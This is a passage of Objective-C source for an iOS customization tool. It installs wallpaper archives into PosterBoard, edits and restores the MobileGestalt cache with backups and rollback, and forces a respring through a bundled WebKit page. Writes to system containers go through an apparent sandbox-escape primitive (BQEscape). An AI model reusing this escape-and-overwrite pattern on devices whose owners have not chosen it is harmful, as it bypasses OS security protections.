                                 userInfo:@{NSLocalizedDescriptionKey: [NSString stringWithFormat:
                                     @"Overlay failed; rollback was incomplete and recovery files were retained: %@", backupRoot]}];
    }
    return ok;
}

static BOOL bq_write_pb_refresh_prefs(NSString *container) {
    NSString *link = nil;
    int64_t h = BQEscape(container, &link);
    if (h < 0) {
        BQLog(@"PB prefs: escape failed (%lld)", (long long)h);
        return NO;
    }
    NSString *prefs = [link stringByAppendingPathComponent:@"Library/Preferences"];
    NSError *dirError = nil;
    [[NSFileManager defaultManager] createDirectoryAtPath:prefs withIntermediateDirectories:YES attributes:nil error:&dirError];
    NSMutableDictionary *d = [@{
        @"PBF_RESET_FILE_PROTECTIONS": @YES,
        @"PBF_LOCALE_DID_CHANGE": @NO,
    } mutableCopy];
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    BOOL usesModernPosters = os.majorVersion > 26 || (os.majorVersion == 26 && os.minorVersion >= 4);
    if (usesModernPosters) {
        d[@"PersistedPosterContainerBundleIdentifiers"] = @[kPBCollectionsModern];
        d[@"CompletedPosterBundleIdentifierMigrations"] = @[
            @"com.apple.Posters.UnityPosterApp.ExtragalacticPoster",
            @"com.apple.Posters.WeatherPosterApp.WeatherPoster",
            @"com.apple.Posters.UnityPosterApp.Unity2025Poster",
            @"com.apple.Posters.UnityPosterApp.UnityPosterExtension",
            @"com.apple.Posters.UnityPosterApp.RhizomePoster",
            @"com.apple.Posters.KaleidoscopePosterApp.KaleidoscopePoster",
        ];
    }
    NSError *serializeError = nil;
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:d
                                                              format:NSPropertyListBinaryFormat_v1_0
                                                             options:0 error:&serializeError];
    NSString *path = [prefs stringByAppendingPathComponent:@"com.apple.PosterBoard.unprotectedUserDefaults.plist"];
    NSError *writeError = nil;
    BOOL ok = data.length && [data writeToFile:path options:NSDataWritingAtomic error:&writeError];
    BQLog(@"PB prefs refresh write=%@ path=%@ error=%@", ok ? @"OK" : @"FAIL", path,
          writeError.localizedDescription ?: dirError.localizedDescription ?: serializeError.localizedDescription ?: @"-");
    BQEndEscape(h);
    return ok;
}

static NSString *bq_descriptor_target(NSString *container, NSString *ext) {
    return [container stringByAppendingPathComponent:
            [NSString stringWithFormat:@"Library/Application Support/PRBPosterExtensionDataStore/%@/Extensions/%@/descriptors",
             bq_pb_store_version(container), ext]];
}

static NSDictionary *bq_install_descriptor(NSString *folder, NSString *container, NSString *ext,
                                           NSString *destName, NSString **err) {
    NSString *target = bq_descriptor_target(container, ext);
    NSString *link = nil;
    int64_t handle = BQEscape(target, &link);
    if (handle < 0) {
        if (err) *err = [NSString stringWithFormat:@"escape to %@ failed (%lld)", ext, (long long)handle];
        return nil;
    }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *destination = [link stringByAppendingPathComponent:destName];
    NSString *staged = [link stringByAppendingPathComponent:[NSString stringWithFormat:@".bq-stage-%@", NSUUID.UUID.UUIDString]];
    NSString *backupName = nil;
    NSString *backup = nil;
    NSError *copyError = nil;
    BOOL ok = [fm copyItemAtPath:folder toPath:staged error:&copyError];
    if (!ok) {
        if (err) *err = [NSString stringWithFormat:@"staging descriptor failed: %@", copyError.localizedDescription ?: @"copy error"];
    } else {
        if ([fm fileExistsAtPath:destination]) {
            backupName = [NSString stringWithFormat:@".bq-backup-%@", NSUUID.UUID.UUIDString];
            backup = [link stringByAppendingPathComponent:backupName];
            ok = [fm moveItemAtPath:destination toPath:backup error:&copyError];
            if (!ok && err) *err = [NSString stringWithFormat:@"could not preserve existing descriptor: %@", copyError.localizedDescription ?: @"move error"];
        }
        if (ok) {
            ok = [fm moveItemAtPath:staged toPath:destination error:&copyError];
            if (ok && !bq_is_descriptor(destination)) {
                ok = NO;
                copyError = [NSError errorWithDomain:NSCocoaErrorDomain code:NSFileReadCorruptFileError
                                             userInfo:@{NSLocalizedDescriptionKey: @"installed folder is missing the PosterBoard descriptor identifier"}];
                [fm removeItemAtPath:destination error:nil];
            }
            if (!ok) {
                [fm removeItemAtPath:staged error:nil];
                NSError *restoreError = nil;
                BOOL restored = !backup || [fm moveItemAtPath:backup toPath:destination error:&restoreError];
                if (!restored) BQLog(@"apply: failed to restore replaced descriptor %@: %@", destName, restoreError.localizedDescription ?: @"unknown error");
                if (err) *err = restored
                    ? [NSString stringWithFormat:@"installing descriptor failed: %@", copyError.localizedDescription ?: @"move error"]
                    : [NSString stringWithFormat:@"installing descriptor failed and its previous copy could not be restored (backup %@): %@",
                       backupName, restoreError.localizedDescription ?: @"unknown error"];
            }
        } else {
            [fm removeItemAtPath:staged error:nil];
        }
    }
    if (!ok) [fm removeItemAtPath:staged error:nil];
    BQEndEscape(handle);
    if (!ok) return nil;

    NSMutableDictionary *record = [@{@"target": target, @"name": destName} mutableCopy];
    if (backupName) record[@"backup"] = backupName;
    return record;
}

static BOOL bq_rollback_descriptors(NSArray<NSDictionary *> *records) {
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL complete = YES;
    for (NSDictionary *record in records.reverseObjectEnumerator) {
        NSString *link = nil;
        int64_t handle = BQEscape(record[@"target"], &link);
        if (handle < 0) {
            BQLog(@"apply rollback: escape failed for %@ (%lld)", record[@"target"], (long long)handle);
            complete = NO;
            continue;
        }
        NSString *destination = [link stringByAppendingPathComponent:record[@"name"]];
        NSError *removeError = nil;
        if ([fm fileExistsAtPath:destination] && ![fm removeItemAtPath:destination error:&removeError]) {
            BQLog(@"apply rollback: remove %@ failed: %@", record[@"name"], removeError.localizedDescription ?: @"unknown error");
            complete = NO;
        }
        NSString *backupName = record[@"backup"];
        if (backupName) {
            NSString *backup = [link stringByAppendingPathComponent:backupName];
            NSError *restoreError = nil;
            if (![fm fileExistsAtPath:backup]) {
                BQLog(@"apply rollback: backup %@ is missing", backupName);
                complete = NO;
            } else if (![fm moveItemAtPath:backup toPath:destination error:&restoreError]) {
                BQLog(@"apply rollback: restore %@ failed: %@", record[@"name"], restoreError.localizedDescription ?: @"unknown error");
                complete = NO;
            }
        }
        BQEndEscape(handle);
    }
    return complete;
}

static void bq_finalize_descriptor_backups(NSArray<NSDictionary *> *records) {
    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSDictionary *record in records) {
        NSString *backupName = record[@"backup"];
        if (!backupName) continue;
        NSString *link = nil;
        int64_t handle = BQEscape(record[@"target"], &link);
        if (handle < 0) {
            BQLog(@"apply: unable to remove descriptor backup %@ (%lld)", backupName, (long long)handle);
            continue;
        }
        NSError *removeError = nil;
        if (![fm removeItemAtPath:[link stringByAppendingPathComponent:backupName] error:&removeError]) {
            BQLog(@"apply: descriptor backup cleanup failed %@: %@", backupName, removeError.localizedDescription ?: @"unknown error");
        }
        BQEndEscape(handle);
    }
}

BOOL BQApplyTendies(NSURL *url, int *count, NSString **err) {
    NSString *backupContainer = BQFindPosterBoardContainer(err);
    if (!backupContainer) return NO;
    NSString *recovery = VTBeginChange(backupContainer, @"Library", err);
    if (!recovery) return NO;
    VTFinishChange(recovery, NO); // Any interrupted import remains recoverable.
    if (url.isFileURL) {
        NSDictionary *attributes = [[NSFileManager defaultManager] attributesOfItemAtPath:url.path error:nil];
        unsigned long long fileSize = [attributes[NSFileSize] unsignedLongLongValue];
        if (fileSize > kMaxTendiesArchiveBytes) {
            if (err) *err = @"ZIP archive exceeds the 256 MB import limit";
            return NO;
        }
    }
    NSData *data = [NSData dataWithContentsOfURL:url];
    if (data.length > kMaxTendiesArchiveBytes) {
        if (err) *err = @"ZIP archive exceeds the 256 MB import limit";
        return NO;
    }
    if (data.length < 4 || ((const uint8_t *)data.bytes)[0] != 'P' || ((const uint8_t *)data.bytes)[1] != 'K') {
        if (err) *err = [NSString stringWithFormat:@"%@ is not a ZIP/tendies", url.lastPathComponent];
        return NO;
    }
    NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:
                     [NSString stringWithFormat:@"bqtendies-%@", NSUUID.UUID.UUIDString]];
    [[NSFileManager defaultManager] createDirectoryAtPath:tmp withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *zerr = nil;
    if (!bq_unzip_data(data, tmp, &zerr)) {
        if (err) *err = zerr ?: @"unzip failed";
        [[NSFileManager defaultManager] removeItemAtPath:tmp error:nil];
        return NO;
    }
    NSArray<NSString *> *folders = bq_find_descriptors(tmp);

    // Container-format tendies preserve IDs and may contain PosterBoard files
    // outside the extension data store. Restore the whole container tree.
    NSString *sourceContainer = [tmp stringByAppendingPathComponent:@"container"];
    NSString *sourceStore = [sourceContainer stringByAppendingPathComponent:
        @"Library/Application Support/PRBPosterExtensionDataStore"];
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL sourceIsDirectory = NO;
    BOOL storeIsDirectory = NO;
    BOOL isContainerFormat = [fm fileExistsAtPath:sourceContainer isDirectory:&sourceIsDirectory] && sourceIsDirectory &&
        [fm fileExistsAtPath:sourceStore isDirectory:&storeIsDirectory] && storeIsDirectory;
    if (isContainerFormat) {
        NSString *container = BQFindPosterBoardContainer(err);
        if (!container) {
            [fm removeItemAtPath:tmp error:nil];
            return NO;
        }
        NSString *link = nil;
        int64_t h = BQEscape(container, &link);
        if (h < 0) {
            if (err) *err = [NSString stringWithFormat:@"escape to PosterBoard container failed (%lld)", (long long)h];
            [fm removeItemAtPath:tmp error:nil];
            return NO;
        }
        NSError *copyError = nil;
        BOOL copied = bq_overlay_directory(sourceContainer, link, &copyError);
        BQEndEscape(h);
        if (copied) {
            BQLog(@"apply: restored full container tree (%lu descriptor(s))",
                  (unsigned long)folders.count);
            bq_write_pb_refresh_prefs(container);
            VTFinishChange(recovery, YES);
            [fm removeItemAtPath:tmp error:nil];
            if (count) *count = MAX(1, (int)folders.count);
            return YES;
        }
        BQLog(@"apply: container overlay failed: %@", copyError.localizedDescription ?: @"unknown error");
        if (err) *err = [NSString stringWithFormat:@"container-format copy failed: %@", copyError.localizedDescription ?: @"unknown error"];
        [fm removeItemAtPath:tmp error:nil];
        return NO;
    }

    if (!folders.count) {
        if (err) *err = [NSString stringWithFormat:@"no descriptors in %@", url.lastPathComponent];
        [fm removeItemAtPath:tmp error:nil];
        return NO;
    }
    BQLog(@"tendies %@: %lu descriptor folder(s)", url.lastPathComponent, (unsigned long)folders.count);

    NSString *container = BQFindPosterBoardContainer(err);
    if (!container) {
        [fm removeItemAtPath:tmp error:nil];
        return NO;
    }

    NSMutableArray<NSDictionary *> *installed = [NSMutableArray array];
    NSString *installFailure = nil;
    for (NSString *folder in folders) {
        // Determine provider from the path inside the archive.
        NSString *ext = bq_pb_provider_for_folder(folder);

        BOOL preserveIDs = [folder containsString:@"/container/"];
        if (!preserveIDs) bq_randomize_descriptor(folder);
        NSString *destName = preserveIDs ? folder.lastPathComponent : NSUUID.UUID.UUIDString;
        NSString *ensureError = nil;
        if (!bq_ensure_pb_descriptors(container, ext, &ensureError)) {
            installFailure = [NSString stringWithFormat:@"Could not prepare %@ descriptors: %@", ext, ensureError ?: @"unknown error"];
            BQLog(@"apply: ensure %@ failed: %@", ext, ensureError ?: @"unknown error");
            break;
        }
        NSString *copyError = nil;
        NSDictionary *record = bq_install_descriptor(folder, container, ext, destName, &copyError);
        if (!record) {
            installFailure = copyError ?: [NSString stringWithFormat:@"Could not install %@", folder.lastPathComponent];
            BQLog(@"apply: install %@ failed: %@", folder.lastPathComponent, installFailure);
            break;
        }
        [installed addObject:record];
        BQLog(@"apply: %@ -> %@", folder.lastPathComponent, ext);
    }

    if (installFailure) {
        BOOL rolledBack = bq_rollback_descriptors(installed);
        [[NSFileManager defaultManager] removeItemAtPath:tmp error:nil];
        if (err) *err = rolledBack
            ? [NSString stringWithFormat:@"Wallpaper import failed; rolled back %lu descriptor(s): %@", (unsigned long)installed.count, installFailure]
            : [NSString stringWithFormat:@"Wallpaper import failed and rollback was incomplete; run Reset PosterBoard before retrying: %@", installFailure];
        return NO;
    }

    if (![installed count] || !bq_write_pb_refresh_prefs(container)) {
        BOOL rolledBack = bq_rollback_descriptors(installed);
        [[NSFileManager defaultManager] removeItemAtPath:tmp error:nil];
        if (err) *err = !installed.count ? @"No descriptors were written" :
            (rolledBack ? @"Could not refresh PosterBoard preferences; imported descriptors were rolled back" :
             @"Could not refresh PosterBoard preferences and rollback was incomplete; run Reset PosterBoard before retrying");
        return NO;
    }
    bq_finalize_descriptor_backups(installed);
    VTFinishChange(recovery, YES);
    [[NSFileManager defaultManager] removeItemAtPath:tmp error:nil];
    if (count) *count = (int)installed.count;
    return YES;
}

BOOL BQResetPosterBoard(NSString **err) {
    NSString *container = BQFindPosterBoardContainer(err);
    if (!container) return NO;
    NSString *recovery = VTBeginChange(container, @"Library", err);
    if (!recovery) return NO;
    VTFinishChange(recovery, NO);
    int removed = 0;
    BOOL accessedProvider = NO;
    NSMutableArray<NSString *> *resetExtensions = [BQPosterBoardExtensions() mutableCopy];
    // Clean the invalid directory written by builds that treated the modern
    // container bundle identifier as a PosterBoard extension identifier.
    [resetExtensions addObject:kPBCollectionsModern];
    for (NSString *ext in resetExtensions) {
        NSString *ensureError = nil;
        if (!bq_ensure_pb_descriptors(container, ext, &ensureError)) {
            BQLog(@"PB reset: ensure %@ failed: %@", ext, ensureError ?: @"unknown error");
            continue;
        }
        NSString *target = [container stringByAppendingPathComponent:
            [NSString stringWithFormat:@"Library/Application Support/PRBPosterExtensionDataStore/%@/Extensions/%@/descriptors",
             bq_pb_store_version(container), ext]];
        NSString *link = nil;
        int64_t h = BQEscape(target, &link);
        if (h < 0) continue;
        accessedProvider = YES;
        NSArray *items = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:link error:nil];
        for (NSString *item in items) {
            if ([[NSFileManager defaultManager] removeItemAtPath:[link stringByAppendingPathComponent:item] error:nil]) removed++;
        }
        BQEndEscape(h);
    }
    BQLog(@"PB reset: removed %d item(s)", removed);
    if (!accessedProvider) {
        if (err) *err = @"Could not access any PosterBoard descriptor provider";
        return NO;
    }
    bq_write_pb_refresh_prefs(container);
    VTFinishChange(recovery, YES);
    return YES;
}

BOOL BQOpenPosterBoard(void) {
    dlopen("/System/Library/Frameworks/MobileCoreServices.framework/MobileCoreServices", RTLD_NOW);
    Class c = NSClassFromString(@"LSApplicationWorkspace");
    if (!c) { BQLog(@"LSApplicationWorkspace missing"); return NO; }
    if (![c respondsToSelector:@selector(defaultWorkspace)]) return NO;
    id ws = ((id (*)(id, SEL))objc_msgSend)(c, @selector(defaultWorkspace));
    if (!ws) return NO;
    if (![ws respondsToSelector:@selector(openApplicationWithBundleID:)]) return NO;
    BOOL opened = ((BOOL (*)(id, SEL, id))objc_msgSend)(ws, @selector(openApplicationWithBundleID:), @"com.apple.PosterBoard");
    BQLog(@"open PosterBoard result=%d", opened);
    return opened;
}

// -------------------------------------------------------------- Gestalt ---
NSString *BQBackupPath(void) {
    return [BQDocuments() stringByAppendingPathComponent:@"OriginalGestalt.plist"];
}

BOOL BQBackupExists(void) {
    return [[NSFileManager defaultManager] fileExistsAtPath:BQBackupPath()];
}

NSString *BQMobileGestaltPath(void) {
    return [kMGCaches stringByAppendingPathComponent:@"com.apple.MobileGestalt.plist"];
}

BOOL BQInPlaceWrite(void) {
    NSNumber *n = [[NSUserDefaults standardUserDefaults] objectForKey:@"BQInPlaceWrite"];
    return n ? n.boolValue : YES;
}

void BQSetInPlaceWrite(BOOL on) {
    [[NSUserDefaults standardUserDefaults] setBool:on forKey:@"BQInPlaceWrite"];
    [[NSUserDefaults standardUserDefaults] synchronize];
    BQLog(@"in-place write = %d", on);
}

static BOOL bq_write_all(int fd, const uint8_t *buf, size_t len) {
    size_t off = 0;
    while (off < len) {
        ssize_t n = write(fd, buf + off, len - off);
        if (n <= 0) return NO;
        off += (size_t)n;
    }
    return YES;
}

static BOOL bq_write_in_place(NSString *path, NSData *data, NSData *original, NSString **err) {
    if (!original.length) {
        if (err) *err = NSLocalizedString(@"in-place write refused because the original file is unavailable", nil);
        return NO;
    }
    int fd = open(path.fileSystemRepresentation, O_RDWR | O_CLOEXEC | O_NOFOLLOW);
    if (fd < 0) {
        int savedErrno = errno;
        if (err) *err = [NSString stringWithFormat:NSLocalizedString(@"in-place open failed (%s)", nil), strerror(savedErrno)];
        return NO;
    }
    BOOL ok = (ftruncate(fd, 0) == 0) &&
              bq_write_all(fd, data.bytes, data.length) &&
              (fsync(fd) == 0);
    int writeErrno = errno ? errno : EIO;
    if (!ok && original.length) {
        BOOL restored = (ftruncate(fd, 0) == 0) &&
                        (lseek(fd, 0, SEEK_SET) >= 0) &&
                        bq_write_all(fd, original.bytes, original.length) &&
                        (fsync(fd) == 0);
        BQLog(@"in-place write failed; original rollback=%@", restored ? @"OK" : @"FAILED");
    }
    close(fd);
    if (!ok && err) *err = [NSString stringWithFormat:NSLocalizedString(@"in-place write failed (%s)", nil), strerror(writeErrno)];
    return ok;
}

static BOOL bq_write_data(NSString *path, NSData *data, NSString **err) {
    NSData *original = [NSData dataWithContentsOfFile:path];
    if (BQInPlaceWrite()) {
        NSString *inPlaceError = nil;
        if (bq_write_in_place(path, data, original, &inPlaceError)) return YES;
        BQLog(@"%@; falling back to atomic replacement", inPlaceError ?: @"in-place write failed");
    }

    // A unique sibling avoids collisions with interrupted or concurrent saves.
    NSString *tmp = [path stringByAppendingFormat:@".bqtmp-%@", NSUUID.UUID.UUIDString];
    int fd = open(tmp.fileSystemRepresentation, O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC | O_NOFOLLOW, 0600);
    if (fd < 0) {
        int savedErrno = errno;
        NSString *atomicError = [NSString stringWithFormat:NSLocalizedString(@"temporary file create failed at %@ (%s)", nil),
                                 path.lastPathComponent, strerror(savedErrno)];
        BQLog(@"%@", atomicError);
        NSString *inPlaceError = nil;
        if (original.length && bq_write_in_place(path, data, original, &inPlaceError)) {
            BQLog(@"atomic temp creation failed; recovered with in-place write");
            return YES;
        }
        if (err) *err = inPlaceError.length
            ? [NSString stringWithFormat:NSLocalizedString(@"%@; fallback: %@", nil), atomicError, inPlaceError]
            : atomicError;
        return NO;
    }
    BOOL tempWritten = bq_write_all(fd, data.bytes, data.length) && fsync(fd) == 0;
    int writeErrno = errno ? errno : EIO;
    close(fd);
    if (!tempWritten) {
        unlink(tmp.fileSystemRepresentation);
        NSString *atomicError = [NSString stringWithFormat:NSLocalizedString(@"temporary file write failed (%s)", nil), strerror(writeErrno)];
        BQLog(@"%@", atomicError);
        NSString *inPlaceError = nil;
        if (original.length && bq_write_in_place(path, data, original, &inPlaceError)) {
            BQLog(@"atomic temp write failed; recovered with in-place write");
            return YES;
        }
        if (err) *err = inPlaceError.length
            ? [NSString stringWithFormat:NSLocalizedString(@"%@; fallback: %@", nil), atomicError, inPlaceError]
            : atomicError;
        return NO;
    }
    int r = rename(tmp.fileSystemRepresentation, path.fileSystemRepresentation);
    if (r != 0) {
        int savedErrno = errno;
        unlink(tmp.fileSystemRepresentation);
        NSString *atomicError = [NSString stringWithFormat:NSLocalizedString(@"rename failed (%s)", nil), strerror(savedErrno)];
        BQLog(@"%@", atomicError);
        NSString *inPlaceError = nil;
        if (original.length && bq_write_in_place(path, data, original, &inPlaceError)) {
            BQLog(@"atomic rename failed; recovered with in-place write");
            return YES;
        }
        if (err) *err = inPlaceError.length
            ? [NSString stringWithFormat:NSLocalizedString(@"%@; fallback: %@", nil), atomicError, inPlaceError]
            : atomicError;
        return NO;
    }
    return YES;
}

NSMutableDictionary *BQLoadGestalt(NSString **err) {
    if (![VTAccessManager.shared allowPrivateOperations:err]) return nil;
    NSString *link = nil;
    int64_t h = BQEscape(kMGCaches, &link);
    if (h < 0) {
        if (err) *err = [NSString stringWithFormat:NSLocalizedString(@"escape to MobileGestalt failed (%lld)", nil), (long long)h];
        return nil;
    }
    NSString *plist = [link stringByAppendingPathComponent:@"com.apple.MobileGestalt.plist"];
    NSData *data = nil; NSMutableDictionary *dict = nil;
    @try {
        data = [NSData dataWithContentsOfFile:plist];
        id value = data ? [NSPropertyListSerialization propertyListWithData:data options:NSPropertyListMutableContainersAndLeaves format:NULL error:nil] : nil;
        dict = [value isKindOfClass:NSMutableDictionary.class] && [value[@"CacheExtra"] isKindOfClass:NSDictionary.class] ? value : nil;
    } @catch (NSException *exception) { if (err) *err = exception.reason; }
    @finally { BQEndEscape(h); }
    if (!dict) {
        if (err) *err = NSLocalizedString(@"MobileGestalt plist missing or invalid", nil);
        return nil;
    }
    NSString *metadataPath = [BQBackupPath() stringByAppendingString:@".metadata.plist"];
    NSDictionary *metadata = [NSDictionary dictionaryWithContentsOfFile:metadataPath];
    if (metadata && (![metadata[@"build"] isEqual:VTOSBuild()] || ![metadata[@"model"] isEqual:VTDeviceModel()])) {
        NSString *archive = [BQBackupPath() stringByAppendingFormat:@".previous-%@", NSUUID.UUID.UUIDString];
        NSError *archiveError = nil;
        if (![NSFileManager.defaultManager moveItemAtPath:BQBackupPath() toPath:archive error:&archiveError]) { if (err) *err = archiveError.localizedDescription; return nil; }
        [NSFileManager.defaultManager moveItemAtPath:metadataPath toPath:[archive stringByAppendingString:@".metadata.plist"] error:nil];
        metadata = nil;
    }
    if (!BQBackupExists() && ![data writeToFile:BQBackupPath() atomically:YES]) { if (err) *err = @"Не удалось сохранить оригинал MobileGestalt. Изменения заблокированы."; return nil; }
    if (metadata && ![metadata[@"sha256"] isEqual:VTSHA256([NSData dataWithContentsOfFile:BQBackupPath()])]) { if (err) *err = @"Контрольная сумма оригинальной копии MobileGestalt изменилась. Изменения заблокированы."; return nil; }
    if (!metadata) {
        NSData *backup = [NSData dataWithContentsOfFile:BQBackupPath()];
        id backupPlist = backup ? [NSPropertyListSerialization propertyListWithData:backup options:0 format:NULL error:nil] : nil;
        if (![backupPlist isKindOfClass:NSDictionary.class] || ![backupPlist[@"CacheExtra"] isKindOfClass:NSDictionary.class]) { if (err) *err = @"Оригинальная копия MobileGestalt повреждена."; return nil; }
        NSDictionary *identity = @{@"build":VTOSBuild(), @"model":VTDeviceModel(), @"sha256":VTSHA256(backup), @"legacy":@(![backup isEqualToData:data])};
        if (![identity writeToFile:metadataPath atomically:YES]) { if (err) *err = @"Не удалось сохранить сведения резервной копии."; return nil; }
    }
    BQLog(@"MG loaded: %lu CacheExtra key(s), %lu byte(s)",
          (unsigned long)[dict[@"CacheExtra"] count], (unsigned long)data.length);
    return dict;
}

BOOL BQSaveGestalt(NSDictionary *dict, NSString **err) {
    if (![VTAccessManager.shared checkWorkingDirectory:err] || ![VTAccessManager.shared allowPrivateOperations:err]) return NO;
    if (![dict isKindOfClass:[NSDictionary class]] || ![dict[@"CacheExtra"] isKindOfClass:NSDictionary.class]) {
        if (err) *err = NSLocalizedString(@"invalid dictionary", nil);
        return NO;
    }
    NSError *e = nil;
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:dict
                                                              format:NSPropertyListBinaryFormat_v1_0
                                                             options:0 error:&e];
    if (!data.length) {
        if (err) *err = [NSString stringWithFormat:NSLocalizedString(@"serialize failed: %@", nil), e];
        return NO;
    }
    if (!BQLoadGestalt(err)) return NO;
    NSString *container = kMGCaches.stringByDeletingLastPathComponent.stringByDeletingLastPathComponent;
    NSString *journal = VTBeginChange(container, @"Library/Caches/com.apple.MobileGestalt.plist", err);
    if (!journal) return NO;
    NSString *link = nil;
    int64_t h = BQEscape(kMGCaches, &link);
    if (h < 0) {
        if (err) *err = [NSString stringWithFormat:NSLocalizedString(@"escape to MobileGestalt failed (%lld)", nil), (long long)h];
        return NO;
    }
    NSString *plist = [link stringByAppendingPathComponent:@"com.apple.MobileGestalt.plist"];
    NSData *original = [NSData dataWithContentsOfFile:plist];
    BOOL ok = bq_write_data(plist, data, err);
    if (ok) {
        NSMutableDictionary *check = [NSMutableDictionary dictionaryWithContentsOfFile:plist];
        if (!check || ![check isEqualToDictionary:dict] || ![[NSData dataWithContentsOfFile:plist] isEqualToData:data]) {
            ok = NO;
            if (err) *err = NSLocalizedString(@"post-write verification failed", nil);
        } else {
            BQLog(@"MG saved: %lu bytes, %lu CacheExtra keys",
                  (unsigned long)data.length, (unsigned long)[check[@"CacheExtra"] count]);
        }
    }
    if (!ok && original) {
        NSString *rollbackError = nil;
        if (!bq_write_data(plist, original, &rollbackError) || ![[NSData dataWithContentsOfFile:plist] isEqualToData:original]) {
            if (err) *err = [NSString stringWithFormat:@"%@\nОткат записи не завершён: %@", err ? *err ?: @"Ошибка записи" : @"Ошибка записи", rollbackError ?: @"нужен Full Boot"];
        }
    }
    BQEndEscape(h);
    VTFinishChange(journal, ok);
    return ok;
}

BOOL BQRestoreGestalt(NSString **err) {
    if (![VTAccessManager.shared checkWorkingDirectory:err] || ![VTAccessManager.shared allowPrivateOperations:err]) return NO;
    NSData *backup = [NSData dataWithContentsOfFile:BQBackupPath()];
    if (!backup.length) {
        if (err) *err = NSLocalizedString(@"backup not found", nil);
        return NO;
    }
    NSDictionary *identity = [NSDictionary dictionaryWithContentsOfFile:[BQBackupPath() stringByAppendingString:@".metadata.plist"]];
    if (identity && (![identity[@"model"] isEqual:VTDeviceModel()] || ![identity[@"build"] isEqual:VTOSBuild()] || ![identity[@"sha256"] isEqual:VTSHA256(backup)])) { if (err) *err = @"Оригинал повреждён или относится к другой сборке iOS. Он сохранён для ручного восстановления."; return NO; }
    id backupPlist = [NSPropertyListSerialization propertyListWithData:backup options:0 format:NULL error:nil];
    if (![backupPlist isKindOfClass:NSDictionary.class] || ![backupPlist[@"CacheExtra"] isKindOfClass:NSDictionary.class]) { if (err) *err = @"Оригинал MobileGestalt повреждён."; return NO; }
    NSString *container = kMGCaches.stringByDeletingLastPathComponent.stringByDeletingLastPathComponent;
    NSString *journal = VTBeginChange(container, @"Library/Caches/com.apple.MobileGestalt.plist", err);
    if (!journal) return NO;
    NSString *link = nil;
    int64_t h = BQEscape(kMGCaches, &link);
    if (h < 0) {
        if (err) *err = [NSString stringWithFormat:NSLocalizedString(@"escape failed (%lld)", nil), (long long)h];
        return NO;
    }
    NSString *plist = [link stringByAppendingPathComponent:@"com.apple.MobileGestalt.plist"];
    BOOL ok = bq_write_data(plist, backup, err);
    if (ok) {
        NSMutableDictionary *check = [NSMutableDictionary dictionaryWithContentsOfFile:plist];
        ok = check && [[NSData dataWithContentsOfFile:plist] isEqualToData:backup];
        BQLog(@"MG restored: %lu bytes ok=%d", (unsigned long)backup.length, ok);
    }
    BQEndEscape(h);
    VTFinishChange(journal, ok);
    if (!ok && err && !*err) *err = @"Восстановление оригинала не прошло проверку записи.";
    return ok;
}

// -------------------------------------------------------------- respring ---
static WKWebView *gRespringWebView __attribute__((unused));
static UIView *gRespringOverlay __attribute__((unused));

static UIWindow *bq_key_window(void) {
    for (UIScene *scene in UIApplication.sharedApplication.connectedScenes) {
        if (![scene isKindOfClass:[UIWindowScene class]]) continue;
        for (UIWindow *w in ((UIWindowScene *)scene).windows) {
            if (w.isKeyWindow) return w;
        }
    }
    return UIApplication.sharedApplication.windows.firstObject;
}

void BQRespring(void) {
    dispatch_async(dispatch_get_main_queue(), ^{
        if (gRespringOverlay || VTRecoveryBusy()) return;
        UIWindow *win = bq_key_window();
        if (!win) { BQLog(@"respring: no window"); return; }
        BQLog(@"respring: NeoSpring start");
        UIView *black = [[UIView alloc] initWithFrame:win.bounds];
        black.backgroundColor = [UIColor blackColor];
        black.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        [win addSubview:black];
        UIActivityIndicatorView *sp = [[UIActivityIndicatorView alloc] initWithActivityIndicatorStyle:UIActivityIndicatorViewStyleLarge];
        sp.center = CGPointMake(black.bounds.size.width / 2.0, black.bounds.size.height / 2.0);
        sp.autoresizingMask = UIViewAutoresizingFlexibleLeftMargin | UIViewAutoresizingFlexibleRightMargin |
                              UIViewAutoresizingFlexibleTopMargin | UIViewAutoresizingFlexibleBottomMargin;
        sp.color = [UIColor whiteColor];
        [sp startAnimating];
        [black addSubview:sp];
        gRespringOverlay = black;
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 12 * NSEC_PER_SEC), dispatch_get_main_queue(), ^{
            if (gRespringOverlay != black) return;
            [gRespringWebView stopLoading]; [gRespringWebView removeFromSuperview]; gRespringWebView = nil;
            [gRespringOverlay removeFromSuperview]; gRespringOverlay = nil;
            UIViewController *vc = win.rootViewController;
            while (vc.presentedViewController) vc = vc.presentedViewController;
            BQAlert(vc, @"Respring не подтверждён", @"Способ WebKit может не работать на этой сборке iOS. Файлы уже сохранены; перезагрузите iPhone вручную для применения.");
        });

        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.25 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
            WKWebViewConfiguration *cfg = [[WKWebViewConfiguration alloc] init];
            cfg.defaultWebpagePreferences.allowsContentJavaScript = YES;
            WKWebView *wv = [[WKWebView alloc] initWithFrame:win.bounds configuration:cfg];
            wv.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
            wv.userInteractionEnabled = NO;
            [win insertSubview:wv belowSubview:black];
            NSString *path = [[NSBundle mainBundle] pathForResource:@"respring" ofType:@"html"];
            if (path.length) {
                NSURL *u = [NSURL fileURLWithPath:path];
                [wv loadFileURL:u allowingReadAccessToURL:[u URLByDeletingLastPathComponent]];
            } else {
                BQLog(@"respring.html missing");
            }
            gRespringWebView = wv;
        });
    });
}
